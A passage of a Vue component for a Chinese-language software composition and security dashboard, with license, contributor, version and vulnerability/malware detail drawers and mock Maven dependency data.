              <span class="card-header-ico lic-attr-ico lic-attr-ico--perm">✓</span>
              <span class="card-title">允许的</span>
              <span class="card-badge">{{ licDetailMap[licList[0].id]?.permissions?.length || 0 }} 项</span>
            </div>
            <div class="ld-tags" v-if="licDetailMap[licList[0].id]?.permissions?.length">
              <span class="ld-tag ld-tag--perm" v-for="(p, i) in licDetailMap[licList[0].id].permissions" :key="i">{{ p }}</span>
            </div>
            <p class="na-text" v-else>—</p>
          </div>
          <div class="info-card-fill lic-attr-card">
            <div class="card-header">
              <span class="card-header-ico lic-attr-ico lic-attr-ico--lim">✕</span>
              <span class="card-title">受限的</span>
              <span class="card-badge">{{ licDetailMap[licList[0].id]?.limitations?.length || 0 }} 项</span>
            </div>
            <div class="ld-tags" v-if="licDetailMap[licList[0].id]?.limitations?.length">
              <span class="ld-tag ld-tag--lim" v-for="(p, i) in licDetailMap[licList[0].id].limitations" :key="i">{{ p }}</span>
            </div>
            <p class="na-text" v-else>—</p>
          </div>
          <div class="info-card-fill lic-attr-card">
            <div class="card-header">
              <span class="card-header-ico lic-attr-ico lic-attr-ico--cond">!</span>
              <span class="card-title">必要的</span>
              <span class="card-badge">{{ licDetailMap[licList[0].id]?.conditions?.length || 0 }} 项</span>
            </div>
            <div class="ld-tags" v-if="licDetailMap[licList[0].id]?.conditions?.length">
              <span class="ld-tag ld-tag--cond" v-for="(p, i) in licDetailMap[licList[0].id].conditions" :key="i">{{ p }}</span>
            </div>
            <p class="na-text" v-else>—</p>
          </div>
        </div>
      </template>
      <!-- 多许可证：一行一个卡片（列表只展示第一个许可证 Apache License 2.0） -->
      <template v-else>
        <div class="card-grid-1col">
          <template v-if="licList.length">
            <div class="info-card-fill lic-card" v-for="lic in licList.slice(0, 1)" :key="lic.id" @click="openLicDetail(lic)">
              <div class="card-header">
                <span class="card-header-ico">©</span>
                <span class="card-title">{{ lic.name }}</span>
                <span class="lic-meta">
                  <span class="badge lic-ver-badge" v-if="licDetailMap[lic.id]?.version">v{{ licDetailMap[lic.id].version }}</span>
                  <span class="badge lic-type-badge">{{ lic.type }}</span>
                  <span class="badge" :class="lic.approvedClass">{{ lic.approvedLabel }}</span>
                </span>
              </div>
              <div class="lic-props">
                <span class="lic-prop lic-prop--perm">允许 {{ lic.permissionCount }} 项</span>
                <span class="lic-prop lic-prop--lim">受限 {{ lic.limitationCount }} 项</span>
                <span class="lic-prop lic-prop--cond">必要 {{ lic.conditionCount }} 项</span>
              </div>
            </div>
          </template>
          <!-- 许可证骨架占位 -->
          <template v-else>
            <div class="info-card-fill lic-card lic-card--sk" v-for="i in 3" :key="i">
              <div class="card-header">
                <span class="card-header-ico">©</span>
                <span class="sk-block sk-block--title"></span>
                <span class="sk-block sk-block--badge"></span>
              </div>
              <div class="sk-lic-rows">
                <div class="sk-info-row" v-for="r in 4" :key="r">
                  <span class="sk-block sk-block--dt"></span>
                  <span class="sk-block sk-block--dd"></span>
                </div>
              </div>
            </div>
          </template>
        </div>
      </template>
    </div>

    <!-- ====== 贡献者信息 Tab ====== -->
    <div v-show="activeTab === 'contrib'" class="tab-panel">
      <div class="card-grid-2col">
        <!-- 贡献者统计 -->
        <div class="info-card-fill">
          <div class="card-header">
            <span class="card-header-ico">♔</span>
            <span class="card-title">贡献者统计</span>
          </div>
          <div class="stat-grid-3">
            <div class="stat-card stat-card--accent">
              <span class="stat-val">{{ contribData.total || '—' }}</span>
              <span class="stat-lbl">总贡献者</span>
            </div>
            <div class="stat-card stat-card--accent">
              <span class="stat-val">{{ contribData.recent || '—' }}</span>
              <span class="stat-lbl">近一年活跃</span>
            </div>
            <div class="stat-card stat-card--accent">
              <span class="stat-val">{{ contribData.commits || '—' }}</span>
              <span class="stat-lbl">总提交数</span>
            </div>
          </div>
        </div>
        <!-- 贡献者列表 -->
        <div class="info-card-fill info-card-fill--wide">
          <div class="card-header">
            <span class="card-header-ico">♛</span>
            <span class="card-title">贡献者排名</span>
            <span class="card-badge" v-if="contribList.length">{{ contribList.length }} 人</span>
          </div>
          <template v-if="contribList.length">
            <div class="contrib-row" v-for="(c, i) in contribList" :key="c.name">
              <span class="contrib-rank" :class="{ 'is-top': i < 3 }">{{ i + 1 }}</span>
              <span class="contrib-avatar sk-avatar">{{ c.name[0] }}</span>
              <span class="contrib-name">{{ c.name }}</span>
              <span class="contrib-bar"><span class="contrib-bar-fill" :style="{ width: c.pct + '%' }"></span></span>
              <span class="contrib-commits">{{ c.commits }} commits</span>
            </div>
          </template>
          <template v-else>
            <div class="contrib-sk-list">
              <div class="sk-contrib-row" v-for="i in 5" :key="i">
                <span class="sk-block sk-block--rank"></span>
                <span class="sk-avatar"></span>
                <span class="sk-block sk-block--cname"></span>
                <span class="sk-block sk-block--cbar"></span>
                <span class="sk-block sk-block--ccnt"></span>
              </div>
            </div>
          </template>
        </div>
      </div>
    </div>

    <!-- ====== 软件版本 Tab ====== -->
    <div v-show="activeTab === 'versions'" class="tab-panel">
      <div class="card-grid-1col">
        <div class="info-card-fill">
          <div class="card-header">
            <span class="card-header-ico">↯</span>
            <span class="card-title">版本历史</span>
            <span class="card-badge" v-if="versionHistory.length">{{ versionHistory.length }} 个版本</span>
            <span class="card-badge card-badge--sk" v-else>— 个版本</span>
          </div>
          <!-- 真实版本列表 -->
          <div class="version-list" v-if="versionHistory.length">
            <div class="version-item" v-for="(row, idx) in versionHistory" :key="row.version" @click="goToVersionIntro(row)">
              <div class="version-left">
                <span class="version-pill" v-if="idx === 0">最新</span>
                <span class="version-num">{{ row.version }}</span>
              </div>
              <div class="version-mid">
                <span class="version-date">{{ row.released }}</span>
                <span class="version-vuln">{{ row.vulnCount ?? '—' }} 个漏洞</span>
              </div>
            </div>
          </div>
          <!-- 版本骨架占位 -->
          <div class="version-sk-list" v-else>
            <div class="sk-version-row" v-for="i in 5" :key="i">
              <div class="sk-version-left">
                <span class="sk-block sk-block--pill"></span>
                <span class="sk-block sk-block--vnum"></span>
              </div>
              <div class="sk-version-mid">
                <span class="sk-block sk-block--vdate"></span>
                <span class="sk-block sk-block--vvuln"></span>
              </div>
              <div class="sk-version-right">
                <span class="sk-block sk-block--vscore"></span>
              </div>
            </div>
          </div>
        </div>
      </div>
    </div>
  </div>

  <!-- ====== 漏洞详情抽屉 ====== -->
  <Teleport to="body">
    <div v-if="securityDetail" class="security-detail-overlay" @click.self="securityDetail = null">
      <aside class="security-detail-drawer" role="dialog" aria-modal="true" :aria-label="securityDetailType === 'malware' ? '恶意代码详情' : securityDetailType === 'sensitive' ? '敏感信息详情' : '不良信息详情'">
        <header class="security-detail-header">
          <h3>{{ securityDetailType === 'malware' ? '恶意代码详情' : securityDetailType === 'sensitive' ? '敏感信息详情' : '不良信息详情' }}</h3>
          <button type="button" aria-label="关闭详情" @click="securityDetail = null">×</button>
        </header>
        <div class="security-detail-body">
          <section class="security-detail-section">
            <h4>文件基本信息</h4>
            <dl class="security-detail-meta security-detail-meta--plain">
              <div>
                <dt>文件名称</dt>
                <dd>
                  <span class="security-detail-text">{{ securityDetail.fileName || '—' }}</span>
                  <button
                    type="button"
                    class="security-copy-btn"
                    title="复制文件名称"
                    @click="copyDetailText(securityDetail.fileName)"
                  >
                    <svg viewBox="0 0 16 16" width="14" height="14" aria-hidden="true"><path d="M5.5 2.5h5A1.5 1.5 0 0 1 12 4v7" fill="none" stroke="currentColor" stroke-width="1.2" /><rect x="2.5" y="4.5" width="7.5" height="8" rx="1.5" fill="none" stroke="currentColor" stroke-width="1.2" /></svg>
                  </button>
                </dd>
              </div>
              <div>
                <dt>{{ securityDetailType === 'bad-info' ? '文件路径' : '文件位置' }}</dt>
                <dd>
                  <span class="security-detail-text" :title="securityDetail.filePath">{{ securityDetail.filePath || '—' }}</span>
                  <button
                    type="button"
                    class="security-copy-btn"
                    title="复制文件路径"
                    @click="copyDetailText(securityDetail.filePath)"
                  >
                    <svg viewBox="0 0 16 16" width="14" height="14" aria-hidden="true"><path d="M5.5 2.5h5A1.5 1.5 0 0 1 12 4v7" fill="none" stroke="currentColor" stroke-width="1.2" /><rect x="2.5" y="4.5" width="7.5" height="8" rx="1.5" fill="none" stroke="currentColor" stroke-width="1.2" /></svg>
                  </button>
                </dd>
              </div>
              <div v-if="securityDetailType === 'bad-info'">
                <dt>行号</dt>
                <dd><span class="security-detail-text">{{ securityDetail.location || '—' }}</span></dd>
              </div>
            </dl>
          </section>
          <section v-if="securityDetailType === 'malware'" class="security-detail-section">
            <h4>威胁内容</h4>
            <table class="security-detail-table">
              <thead><tr><th>检测结果</th></tr></thead>
              <tbody><tr><td>{{ securityDetail.threatContent || '—' }}</td></tr></tbody>
            </table>
          </section>
          <section v-if="securityDetailType === 'sensitive'" class="security-detail-section">
            <h4>检测结果</h4>
            <table class="sd-trace-table sd-trace-table--head">
              <colgroup><col class="sd-col-file" /><col class="sd-col-line" /><col class="sd-col-desc" /></colgroup>
              <thead><tr><th>文件名</th><th>行号</th><th>跟踪节点描述</th></tr></thead>
            </table>
            <div class="sd-trace-scroll">
              <table class="sd-trace-table">
                <colgroup><col class="sd-col-file" /><col class="sd-col-line" /><col class="sd-col-desc" /></colgroup>
                <tbody>
                  <tr
                    v-for="trace in SENSITIVE_TRACES"
                    :key="`${trace.fileName}-${trace.line}-${trace.desc}`"
                    :class="{ 'is-active': activeFileName === trace.fileName && activeTraceLine === trace.line }"
                    @click="focusTraceLine(trace)"
                  >
                    <td>{{ trace.fileName }}</td>
                    <td>{{ trace.line }}</td>
                    <td>{{ trace.desc }}</td>
                  </tr>
                </tbody>
              </table>
            </div>
          </section>
          <section v-if="securityDetailType === 'bad-info'" class="security-detail-section">
            <h4>代码片段</h4>
            <div class="bad-info-code">
              <div v-for="line in securityDetail.codeLines" :key="line.number" class="bad-info-code-line">
                <span class="bad-info-line-number">{{ line.number }}</span>
                <code><template v-for="(part, index) in line.parts" :key="index"><mark v-if="part.hit">{{ part.text }}</mark><template v-else>{{ part.text }}</template></template></code>
              </div>
            </div>
          </section>
          <section v-if="securityDetailType === 'bad-info'" class="security-detail-section">
            <h4>处置建议</h4>
            <div class="security-detail-advice">{{ securityDetail.advice || '—' }}</div>
          </section>
          <section v-if="securityDetailType === 'sensitive'" class="security-detail-section">
            <h4>代码文件</h4>
            <div class="sd-file-name">{{ activeFileName }}</div>
            <div class="sd-code-box">
              <div
                v-for="line in activeFileLines"
                :key="`${activeFileName}-${line.number}`"
                :class="['sd-code-line', { 'is-hit': activeTraceLine === line.number }]"
                :ref="(el) => setCodeLineRef(line.number, el)"
              >
                <span class="sd-code-num">{{ line.number }}</span>
                <code v-html="codeHtmlOf(line)"></code>
              </div>
            </div>
          </section>
          <section v-if="securityDetailType === 'malware'" class="security-detail-section">
            <h4>关键日志</h4>
            <div v-if="securityDetail.matchedRules?.length" class="security-detail-log">
              <pre>{{ logTextOf(securityDetail.matchedRules) }}</pre>
            </div>
            <p v-else class="security-detail-empty">暂无命中日志</p>
          </section>
        </div>
      </aside>
    </div>
  </Teleport>

  <Teleport to="body">
    <div v-if="vulnDetail" class="vd-overlay" @click.self="vulnDetail = null">
      <div class="vd-drawer">
        <div class="vd-drawer-hd">
          <div class="vd-drawer-title">
            <h3 class="vd-cve">{{ vulnDetail.cve_id }}</h3>
            <p class="vd-name">{{ vulnDetail.vuln_name }}</p>
          </div>
          <button type="button" class="vd-drawer-close" @click="vulnDetail = null">×</button>
        </div>
        <div class="vd-drawer-body">
          <dl class="vd-dl">
            <div class="vd-dl-row"><dt>风险等级</dt><dd><span class="vuln-level" :class="'level--' + detailLevel">{{ detailLevelLabel }}</span></dd></div>
            <div class="vd-dl-row"><dt>组件名称</dt><dd>{{ vulnDetail.component_name || '—' }}</dd></div>
            <div class="vd-dl-row"><dt>攻击向量</dt><dd>{{ attrLabel('attack_vector', vulnDetail.attack_vector) }}</dd></div>
            <div class="vd-dl-row"><dt>攻击复杂度</dt><dd>{{ attrLabel('attack_complexity', vulnDetail.attack_complexity) }}</dd></div>
            <div class="vd-dl-row"><dt>用户交互</dt><dd>{{ attrLabel('user_interaction', vulnDetail.user_interaction) }}</dd></div>
            <div class="vd-dl-row"><dt>所需权限</dt><dd>{{ attrLabel('privileges_required', vulnDetail.privileges_required) }}</dd></div>
            <div class="vd-dl-row"><dt>发布时间</dt><dd>{{ vulnDetail.publish_time || vulnDetail.publish_date || '—' }}</dd></div>
          </dl>
          <section class="vd-section"><h4>漏洞描述</h4><p>{{ vulnDetail.summary || vulnDetail.vul_description || '—' }}</p></section>
          <section class="vd-section" v-if="vulnDetail.fix_suggestion"><h4>修复建议</h4><p>{{ vulnDetail.fix_suggestion }}</p></section>
          <section class="vd-section" v-if="vulnRefs.length">
            <h4>参考链接</h4>
            <ul class="vd-refs">
              <li v-for="(u, i) in vulnRefs" :key="i"><a :href="u" target="_blank" rel="noopener noreferrer">{{ u }}</a></li>
            </ul>
          </section>
          <section class="vd-section" v-if="vulnDetail.source_ref"><h4>来源</h4><a class="vd-source" :href="vulnDetail.source_ref" target="_blank" rel="noopener noreferrer">{{ vulnDetail.source_ref }}</a></section>
        </div>
      </div>
    </div>
  </Teleport>

  <!-- ====== 0Day 漏洞详情抽屉 ======
       字段严格按样例文档六项：类别 / 描述 / 等级 / 涉及组件 / 涉及文件 / 影响。
       刻意不渲染：修复建议、参考链接、来源、CVSS 属性、验证状态、行号与代码片段。
       风险评分与发布时间按文档要求显示「—」，不用等级或平台同步时间顶替。 -->
  <Teleport to="body">
    <div v-if="zerodayDetail" class="vd-overlay" @click.self="zerodayDetail = null">
      <div class="vd-drawer">
        <div class="vd-drawer-hd">
          <div class="vd-drawer-title">
            <h3 class="vd-cve">
              <span class="vuln-zd-tag vuln-zd-tag--lg">0Day</span>
              <span class="vd-zd-title">{{ zerodayDetail.vulnerability_types || '—' }}</span>
            </h3>
            <p class="vd-name">{{ zerodayDetail.affected_components || '—' }}</p>
          </div>
          <button type="button" class="vd-drawer-close" @click="zerodayDetail = null">×</button>
        </div>
        <div class="vd-drawer-body">
          <dl class="vd-dl">
            <div class="vd-dl-row"><dt>漏洞等级</dt><dd><span class="vuln-level" :class="'level--' + zerodayDetailLevel">{{ zerodayDetailLevelLabel }}</span></dd></div>
            <div class="vd-dl-row"><dt>漏洞类别</dt><dd>{{ zerodayDetail.vulnerability_types || '—' }}</dd></div>
            <div class="vd-dl-row"><dt>涉及组件</dt><dd>{{ zerodayDetail.affected_components || '—' }}</dd></div>
            <div class="vd-dl-row"><dt>涉及文件</dt><dd class="mono-text">{{ zerodayDetail.affected_files || '—' }}</dd></div>
            <!-- 发布时间：0Day 样例未提供，按文档要求显示「—」 -->
            <div class="vd-dl-row"><dt>发布时间</dt><dd class="vd-muted">—</dd></div>
          </dl>
          <section class="vd-section"><h4>漏洞描述</h4><p>{{ zerodayDetail.summary || '—' }}</p></section>
          <section class="vd-section"><h4>漏洞影响</h4><p>{{ zerodayDetail.impact || '—' }}</p></section>
        </div>
      </div>
    </div>
  </Teleport>

  <Teleport to="body">
    <div v-if="licDetail" class="ld-overlay" @click.self="closeLicDetail">
      <div class="ld-drawer">
        <div class="ld-drawer-hd">
          <div class="ld-drawer-title">
            <h3 class="ld-name">{{ licDetail.name }}</h3>
            <div class="ld-sub">
              <span class="badge lic-type-badge">{{ licDetail.type }}</span>
              <span class="badge lic-st--ok">{{ licDetail.status }}</span>
            </div>
          </div>
          <button type="button" class="ld-drawer-close" @click="closeLicDetail">×</button>
        </div>
        <div class="ld-drawer-body">
          <dl class="ld-dl">
            <div class="ld-dl-row"><dt>许可证名称</dt><dd>{{ licDetail.name }}</dd></div>
            <div class="ld-dl-row"><dt>版本</dt><dd class="mono-text">{{ licDetail.version || '—' }}</dd></div>
            <div class="ld-dl-row"><dt>类型</dt><dd>{{ licDetail.type || '—' }}</dd></div>
            <div class="ld-dl-row"><dt>状态</dt><dd><span class="badge lic-st--ok">{{ licDetail.status || '—' }}</span></dd></div>
          </dl>

          <!-- 许可证属性：允许的 -->
          <section class="ld-section" v-if="licDetail.permissions?.length">
            <h4 class="ld-section-title ld-section-title--perm">
              <span class="ld-section-ico">✓</span> 允许的
            </h4>
            <div class="ld-tags">
              <span class="ld-tag ld-tag--perm" v-for="(p, i) in licDetail.permissions" :key="i">{{ p }}</span>
            </div>
          </section>

          <!-- 许可证属性：受限的 -->
          <section class="ld-section" v-if="licDetail.limitations?.length">
            <h4 class="ld-section-title ld-section-title--lim">
              <span class="ld-section-ico">✕</span> 受限的
            </h4>
            <div class="ld-tags">
              <span class="ld-tag ld-tag--lim" v-for="(p, i) in licDetail.limitations" :key="i">{{ p }}</span>
            </div>
          </section>

          <!-- 许可证属性：必要的 -->
          <section class="ld-section" v-if="licDetail.conditions?.length">
            <h4 class="ld-section-title ld-section-title--cond">
              <span class="ld-section-ico">!</span> 必要的
            </h4>
            <div class="ld-tags">
              <span class="ld-tag ld-tag--cond" v-for="(p, i) in licDetail.conditions" :key="i">{{ p }}</span>
            </div>
          </section>

          <!-- 描述 -->
          <section class="ld-section" v-if="licDetail.description">
            <h4 class="ld-section-title">描述</h4>
            <p class="ld-desc">{{ licDetail.description }}</p>
          </section>
        </div>
      </div>
    </div>
  </Teleport>

    <BaselineCheckSidebar
      v-if="govItem && checkOpen && !vulnDetail"
      :item="govItem"
      @toggle="toggleCheck"
      @saved="onBaselineSaved"
    />
  </div>
</template>

<script setup>
import { ref, reactive, computed, onMounted, watch, nextTick } from 'vue'
import { useRoute, useRouter } from 'vue-router'
import BaselineCheckSidebar from '../admin/governance-latest/components/BaselineCheckSidebar.vue'
import { softwareList } from '../admin/governance-latest/data/governanceStore.js'
import { sbomOf, withGlobalState, dedupeByPurl, GLOBAL_STATE_LABEL } from '../admin/governance-components/data/componentSbom.js'
import * as echarts from 'echarts'

const props=defineProps({inspectionSnapshot:Object,externalBaseline:Boolean})
const emit=defineEmits(['baseline'])
const route = useRoute()
const router = useRouter()

/**
 * 从治理页带 ?govId=<治理软件id> 进入时，在右侧挂载「基线核查」侧栏，
 * 让核查与详情在同一屏对照，不再跳来跳去。
 */
/** 组件入库：带着软件上下文进入组件选择页 */
function openComponentGovernance() {
  const it = govItem.value
  if (!it) return
  router.push({
    path: '/software/admin-components',
    query: { software: it.id, name: it.name, version: it.version || '' },
  })
}

function onBaselineSaved() {
  /* 侧栏内部已将判定写回治理软件并同步评估状态，此处保留扩展点 */
}

/* ===== 数据源 ===== */
import { getComponentMock } from '../../data/componentDetailMocks.js'
import { getZerodayByComponent } from '../../data/zerodayMocks.js'

// 组件标识：先取路由 param，其次取 ?id=（本页面路由 /software/detail 没有 :id 参数，
// 需要在软件库里切换查看不同组件时靠 query 传入），都没有则回落默认组件。
const compId = computed(() => {
  if (route.params.id) return route.params.id
  const q = route.query.id
  const qStr = Array.isArray(q) ? q[0] : q
  const raw = qStr != null ? String(qStr).trim() : ''
  return raw || 'vertx-web-sstore-cookie'
})
/** 治理软件：从治理页带 ?id=<治理软件id> 进入时，用它的数据渲染 */
const govItem = computed(() => {
  if(props.inspectionSnapshot)return props.inspectionSnapshot
  const id = String(route.query.id || '')
  if (!id) return null
  return softwareList.value.find((s) => String(s.id) === id) || null
})

/** 基线核查侧栏开合：默认展开，?check=0 表示收起 */
const checkOpen = computed(() => !props.externalBaseline && String(route.query.check || '1') !== '0')
function toggleCheck() {
  if(props.externalBaseline){emit('baseline');return}
  router.replace({ query: { ...route.query, check: checkOpen.value ? '0' : '1' } })
}

/** 侧栏是否实际显示：打开漏洞详情抽屉时自动让位，避免两个面板叠在右侧 */
const showSidebar = computed(() => !!govItem.value && checkOpen.value && !vulnDetail.value)

/** 数据源：优先治理软件（扫描详情），否则回落到组件 mock */
const comp = computed(() => {
  const base = getComponentMock(compId.value)
  const it = govItem.value
  if (!it) return base
  const kloc = Number(String(it.codeSize || '').replace(/[^\d.]/g, ''))
  return {
    ...base,
    name: it.name,
    version: it.version,
    language: it.lang,
    score: it.score ?? base.score,
    vulnCount: it.vulnCount ?? base.vulnCount,
    license: { ...(base.license || {}), names: it.license ? [it.license] : [] },
    descriptionZh: it.desc || base.descriptionZh,
    codeLines: Number.isFinite(kloc) && kloc > 0 ? kloc : base.codeLines,
    scm: it.repoUrl || base.scm,
    author: it.developer || base.author,
    released: it.createdAt || base.released,
  }
})

const displayPkg = computed(() => {
  const c = comp.value
  if (!c) return {}
  return {
    name: c.name || '—',
    version: c.version || '—',
    language: c.language || '—',
    score: c.score ?? null,
    vulnCount: c.vulnCount ?? null,
    author: c.author || '—',
    released: c.released || '—',
    industry: c.industry || '—',
    lastUpdated: c.lastUpdated || null,
    description: c.descriptionZh || c.descriptionEn || '暂无描述信息',
    license: c.license || null,
    links: c.links || null,
    tags: c.tags || [],
    // 模板化介绍区（固定六块）字段
    versionDesc: c.versionDesc || '',
    overviewParagraphs: c.overviewParagraphs || [],
    envRequirement: c.envRequirement || '',
    installCmd: c.installCmd || '',
    quickStart: c.quickStart || '',
    projectStructure: c.projectStructure || '',
    features: c.features || [],
    // 右栏：源码地址
    scm: c.scm || '',
    sourcePkgList: c.sourcePkgList || [],
    signUrl: c.signUrl || '',
    sourceUrl: c.sourceUrl || '',
    copyrightUrl: c.copyrightUrl || '',
    // 右栏：参考信息
    codeLines: c.codeLines ?? null,
    vitality: c.vitality || '',
    eolDate: c.eolDate || '',
    integrationRisk: c.integrationRisk || '',
  }
})

/* ===== Tab ===== */
// 版本数量动态显示；其余标签按需求调整
const tabs = computed(() => [
  { key: 'intro', label: '版本信息' },
  { key: 'deps', label: '依赖关系' },
  { key: 'vuln', label: '漏洞信息' },
  { key: 'safety', label: '安全合规' },
  { key: 'sbom', label: '软件物料清单' },
  { key: 'contrib', label: '贡献者信息' },
  { key: 'license', label: '许可证信息' },
])
const activeTab = ref('intro')
const activeSecurityTab = ref('malware')
const allowedTabs = ['intro', 'deps', 'vuln', 'safety', 'malware', 'sbom', 'contrib', 'license']

function setTab(key) {
  const resolvedKey = key === 'malware' ? 'safety' : key
  activeTab.value = resolvedKey
  if (key === 'malware') activeSecurityTab.value = 'malware'
  router.replace({ query: { ...route.query, tab: resolvedKey } })
}
function setSecurityTab(key) {
  activeSecurityTab.value = key
}
function goToVersionIntro(row) {
  router.push({ name: 'software-detail', query: { tab: 'intro', v: row.version } })
}

/**
 * 轻量 Markdown 渲染（仅支持 **加粗** 与 `行内代码`）。
 * 先整体 HTML 转义，再做替换，避免文案里的尖括号被当成标签执行。
 */
function renderMd(text) {
  if (!text) return ''
  return String(text)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/\*\*(.+?)\*\*/g, '<strong>$1</strong>')
    .replace(/`([^`]+)`/g, '<code class="sd-inline-code">$1</code>')
}

/**
 * 复制安装命令 / 示例代码。
 * 失败时静默处理（不伪造「已复制」提示），把结果如实写回按钮文案。
 */
const copiedKey = ref('')
async function copyCode(text) {
  if (!text) return
  try {
    if (navigator.clipboard?.writeText) {
      await navigator.clipboard.writeText(text)
    } else {
      const ta = document.createElement('textarea')
      ta.value = text
      ta.style.position = 'fixed'
      ta.style.opacity = '0'
      document.body.appendChild(ta)
      ta.select()
      document.execCommand('copy')
      document.body.removeChild(ta)
    }
    copiedKey.value = text
    setTimeout(() => {
      if (copiedKey.value === text) copiedKey.value = ''
    }, 1500)
  } catch (e) {
    copiedKey.value = ''
  }
}

onMounted(() => {
  const t = route.query.tab
  const tStr = Array.isArray(t) ? t[0] : t
  if (tStr && allowedTabs.includes(String(tStr))) {
    activeTab.value = String(tStr) === 'malware' ? 'safety' : String(tStr)
    if (String(tStr) === 'malware') activeSecurityTab.value = 'malware'
  }
  // 兼容旧链接：0Day 原先是漏洞 Tab 内的二级切换（?vsub=zeroday），
  // 现已是独立顶层页签，这里把老链接平滑映射过去，避免停留在一个不存在的位置。
  const s = route.query.vsub
  const sStr = Array.isArray(s) ? s[0] : s
  if (sStr === 'zeroday') activeTab.value = 'zeroday'
})

/* ===== 依赖数据（真实接口结构） ===== */
// 直接依赖
const depList = [
  { id: 212817, component_name: 'commons-codec 1.18.0', group_id: 'commons-codec', artifact_id: 'commons-codec', component_code: '3b9605e11ac6464b839da770fac9e3f7', version: '1.18.0', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 212818, component_name: 'commons-io 2.19.0', group_id: 'commons-io', artifact_id: 'commons-io', component_code: '7a56bde9c83f4fffb8a53cd0fedaeb3c', version: '2.19.0', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 212819, component_name: 'commons-lang3 3.17.0', group_id: 'org.apache.commons', artifact_id: 'commons-lang3', component_code: 'a85fb4eb42c148b28296bd2ba812963d', version: '3.17.0', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 212820, component_name: 'easymock 5.5.0', group_id: 'org.easymock', artifact_id: 'easymock', component_code: '3e48f88878444c18ae3e0c3fd7b01367', version: '5.5.0', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 212821, component_name: 'guava-testlib 33.3.1-jre', group_id: 'com.google.guava', artifact_id: 'guava-testlib', component_code: 'dcac4f2fb0984c68ae2713b95a4b789c', version: '33.3.1-jre', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 212822, component_name: 'junit-jupiter-engine UNKNOWN', group_id: 'org.junit.jupiter', artifact_id: 'junit-jupiter-engine', component_code: null, version: 'UNKNOWN', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 212823, component_name: 'junit-jupiter-params UNKNOWN', group_id: 'org.junit.jupiter', artifact_id: 'junit-jupiter-params', component_code: null, version: 'UNKNOWN', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
]
// 传递依赖
const transitiveDeps = [
  { id: 513628, component_name: 'commons-io 2.18.0', group_id: 'commons-io', artifact_id: 'commons-io', component_code: null, version: '2.18.0', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513629, component_name: 'byte-buddy 1.17.5', group_id: 'net.bytebuddy', artifact_id: 'byte-buddy', component_code: null, version: '1.17.5', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513630, component_name: 'byte-buddy-agent 1.17.5', group_id: 'net.bytebuddy', artifact_id: 'byte-buddy-agent', component_code: null, version: '1.17.5', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513631, component_name: 'jimfs 1.3.0', group_id: 'com.google.jimfs', artifact_id: 'jimfs', component_code: null, version: '1.3.0', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513632, component_name: 'jmh-core UNKNOWN', group_id: 'org.openjdk.jmh', artifact_id: 'jmh-core', component_code: null, version: 'UNKNOWN', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513633, component_name: 'junit-jupiter UNKNOWN', group_id: 'org.junit.jupiter', artifact_id: 'junit-jupiter', component_code: null, version: 'UNKNOWN', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513634, component_name: 'junit-pioneer UNKNOWN', group_id: 'org.junit-pioneer', artifact_id: 'junit-pioneer', component_code: null, version: 'UNKNOWN', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513635, component_name: 'mockito-inline UNKNOWN', group_id: 'org.mockito', artifact_id: 'mockito-inline', component_code: null, version: 'UNKNOWN', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513636, component_name: 'commons-text 1.12.0', group_id: 'org.apache.commons', artifact_id: 'commons-text', component_code: null, version: '1.12.0', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513637, component_name: 'easymock 5.4.0', group_id: 'org.easymock', artifact_id: 'easymock', component_code: null, version: '5.4.0', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513638, component_name: 'hamcrest 3.0', group_id: 'org.hamcrest', artifact_id: 'hamcrest', component_code: null, version: '3.0', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513639, component_name: 'jmh-core 1.37', group_id: 'org.openjdk.jmh', artifact_id: 'jmh-core', component_code: null, version: '1.37', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513640, component_name: 'jmh-generator-annprocess 1.37', group_id: 'org.openjdk.jmh', artifact_id: 'jmh-generator-annprocess', component_code: null, version: '1.37', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513641, component_name: 'jsr305 3.0.2', group_id: 'com.google.code.findbugs', artifact_id: 'jsr305', component_code: null, version: '3.0.2', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513642, component_name: 'junit-pioneer 1.9.1', group_id: 'org.junit-pioneer', artifact_id: 'junit-pioneer', component_code: null, version: '1.9.1', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513644, component_name: 'asm 9.7.1', group_id: 'org.ow2.asm', artifact_id: 'asm', component_code: null, version: '9.7.1', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513645, component_name: 'byte-buddy 1.15.10', group_id: 'net.bytebuddy', artifact_id: 'byte-buddy', component_code: null, version: '1.15.10', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513646, component_name: 'dexmaker UNKNOWN', group_id: 'org.droidparts.dexmaker', artifact_id: 'dexmaker', component_code: null, version: 'UNKNOWN', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
  { id: 513647, component_name: 'junit UNKNOWN', group_id: 'junit', artifact_id: 'junit', component_code: null, version: 'UNKNOWN', language: 'Java', software_name: 'Apache Maven Help Plugin', has_children: false },
